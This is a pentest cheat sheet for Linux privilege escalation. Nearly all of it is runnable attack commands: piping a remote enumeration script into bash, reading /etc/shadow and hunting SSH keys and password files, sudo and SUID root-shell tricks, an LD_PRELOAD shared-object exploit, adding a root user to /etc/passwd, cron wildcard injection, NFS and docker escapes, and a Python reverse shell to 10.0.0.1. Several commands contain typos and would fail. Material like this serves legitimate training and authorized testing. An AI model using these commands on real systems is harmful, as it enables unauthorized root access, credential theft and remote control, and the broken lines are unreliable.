# 10 — Linux Privilege Escalation

[← Back to index](README.md)

## 10.1 Automated Enumeration

```bash
# LinPEAS — most comprehensive
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | bash 2>/dev/null | tee /tmp/linpeas.txt

# pspy — watch for cron jobs without root
chmod +x /tmp/pspy64 && /tmp/pspy64

# linux-exploit-suggester
chmod +x /tmp/les.sh && /tmp/les.sh 2>/dev/null

# lse (linux smart enumeration)
chmod +x /tmp/lse.sh && /tmp/lse.sh -l 2
```

## 10.2 Manual Enumeration Checklist

```bash
# Identity
id && whoami && hostname
env
history 
cat /etc/os-release && uname -a

# Sudo rights (most important first check)
sudo -l
sudo --version (eg; Sudo version 1.9.16p2)

# SUID binaries
find / -perm -u=s -type f 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null
# For example  '/usr/bin/gawk cap_dac_read_search=ep' ; any unprivileged user can read arbitrary files on the Linux system


# Cron jobs
cat /etc/crontab
ls -la /etc/cron*
crontab -l

# Writable files and directories
find / -writable -type f 2>/dev/null | grep -v proc
find / -writable -type d 2>/dev/null
find / -perm -222 -type d 2>/dev/null
find / -perm -o w -type d 2>/dev/null
find / -perm -o x -type d 2>/dev/null

find / -path /proc -prune -o -type f -writable -print 2>/dev/null
find / -path /proc -prune -o -type d -writable -print 2>/dev/null

# Network and internal services
netstat -lt
netstat -ano
ss -tlnp && netstat -tulpn 2>/dev/null
cat /etc/hosts

# If SSH open Local Port-forward 
ssh -L 8080:127.0.0.1:80 $usrname@$IP

# Sensitive files
cat /etc/passwd && cat /etc/shadow 2>/dev/null
find / -name pass*.txt
find / -name '*.bak' -o -name '*.old' -o -name 'id_rsa' 2>/dev/null
find / -name '*.conf' -o -name 'config.php' -o -name '.env' 2>/dev/null | xargs grep -l 'password' 2>/dev/null

find . -name flag.txt
find /home -name flat.txt
find / -tpye d -name config
find / -type f -perm 0777
find / -perm -a=x
find /home -user $username
find / -mtime -10
find / -atime -10
find / -cmin -60
find / -amin -60 

# Processes
ps aux | grep root
```

## 10.3 Sudo Abuse — GTFOBins

```bash
# Check sudo rights
sudo -l

# Common sudo escalations (always check gtfobins.github.io):
sudo vim -c ':!/bin/bash'
sudo find . -exec /bin/bash \; -quit
sudo python3 -c 'import os; os.system("/bin/bash")'
sudo awk 'BEGIN {system("/bin/bash")}'
# sudo less /etc/passwd  ->  !/bin/bash
# sudo nano  ->  Ctrl+R Ctrl+X  ->  reset; bash 1>&0 2>&0
```

```bash
# Sudo env_keep LD_PRELOAD exploitation
cat > /tmp/shell.c << 'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() { setgid(0); setuid(0); system("/bin/bash"); }
EOF
gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so any_allowed_sudo_command
```

## 10.4 SUID Binary Abuse

```bash
# Find SUID binaries
find / -perm -u=s -type f 2>/dev/null
# Check each on GTFOBins -> SUID section: https://gtfobins.github.io/#+suid

# Common SUID escalations:
# /usr/bin/find
find . -exec /bin/sh -p \; -quit

# /usr/bin/python3
python3 -c 'import os; os.execl("/bin/bash", "bash", "-p")'

# /usr/bin/cp — overwrite /etc/passwd
openssl passwd -1 -salt abc password123
echo 'hacker:HASH:0:0:root:/root:/bin/bash' >> /etc/passwd

# Custom SUID — check with strings and ltrace
strings /path/to/suid_binary
ltrace /path/to/suid_binary
strace /path/to/suid_binary 2>&1 | grep exec
```

## 10.5 Cron Job Exploitation

```bash
# Watch for cron jobs running as root
/tmp/pspy64
# Look for UID=0 processes

# If cron runs a writable script:
echo 'chmod +s /bin/bash' >> /path/to/cron_script.sh
# Wait for cron, then: /bin/bash -p

# Wildcard injection in tar/find cron commands
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh privesc.sh'
cat > privesc.sh << 'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x privesc.sh
```

## 10.6 Capabilities & Other Vectors

```bash
# Capabilities
getcap -r / 2>/dev/null
# cap_setuid -> python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"])'

# Writable /etc/passwd
openssl passwd -1 -salt xyz newpassword
echo 'hacker:$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

```bash
# NFS no_root_squash
cat /etc/exports                # Look for no_root_squash
showmount -e TAEGET_IP

mkdir /tmp/nfs
sudo mount -t nfs TARGET:/share /mnt/nfs
sudo cp /bin/bash /mnt/nfs/ && sudo chmod +s /mnt/nfs/bash
# On target: /share/bash -p
```

```bash
# If you can edit on targeted machine `/etc/exports`
/root *(rw,sync,no_subtree_check,no_root_squash)

# On Kali
mkdir /tmp/nfs
sudo mount -t nfs TARGET:/share /mnt/nfs
sudo chown root:root /tmp/nfs
sudo chmod 4755 /tmp/nfs
sudo mount -t nfs TARTET:/share /mnt/nfs
```

```bash
# Docker group
id | grep docker
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# LXD group
id | grep lxd
# Import alpine image, create privileged container, mount host /

# Kernel exploits (last resort)
uname -r
/tmp/les.sh 2>/dev/null | grep -i 'highly probable'
```

- [HackTricks](https://hacktricks.wiki/en/linux-hardening/main-system-information/linux-privilege-escalation-checklist.html) - Linux Privilege Escalation Checklist

---

[← Prev: 09 — Shells & Payloads](10-shells-and-payloads.md) | [Next: 11 — Windows Privilege Escalation →](12-windows-privilege-escalation.md)
